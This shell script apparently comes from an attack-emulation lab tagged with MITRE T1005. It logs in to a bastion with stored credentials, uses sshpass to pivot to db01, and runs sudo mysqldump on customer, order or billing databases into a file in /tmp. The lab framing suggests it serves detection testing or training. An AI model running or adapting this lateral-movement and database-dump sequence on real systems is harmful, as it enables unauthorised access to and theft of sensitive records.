#!/bin/sh
# Data theft: reach db01 through bastion and dump the database (T1005).
STEP_TOTAL=2; . /lab/attacks/lib.sh
use_ip
step "Logging in to bastion, then db01"
break_in bastion true
db=$(pick 1 customers orders billing --all-databases)
step "Dumping the database on db01 ($db)"
case "$db" in --*) arg="$db" ;; *) arg="--databases $db" ;; esac
ssh_try bastion "$CREDS_USER" "$CREDS_PASS" \
  "sshpass -p '$CREDS_PASS' ssh $SSHOPT $CREDS_USER@db01 'sudo /usr/local/bin/mysqldump $arg > /tmp/dump_$(rand 1000 9999).sql; echo dumped on \$(hostname)'" \
  && say "db01: mysqldump $arg"
done_attack "data theft finished"
